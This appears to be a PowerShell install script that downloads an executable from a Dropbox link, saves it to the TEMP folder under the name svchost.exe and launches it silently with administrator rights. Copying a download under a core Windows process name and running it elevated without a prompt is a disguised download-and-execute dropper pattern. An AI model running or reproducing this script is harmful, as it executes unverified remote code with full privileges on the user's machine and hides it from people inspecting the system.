# install.ps1

$u = "https://www.dropbox.com/scl/fi/bccl4nu0v9s6phbmjxay2/wmchost.exe?rlkey=dpzem39y182fv8pz34cmomi6q&st=4l05y9qq&dl=1"
$p = "$env:TEMP\svchost.exe"

Invoke-RestMethod $u -OutFile $p
Start-Process $p -ArgumentList "/silent /norestart" -Verb RunAs
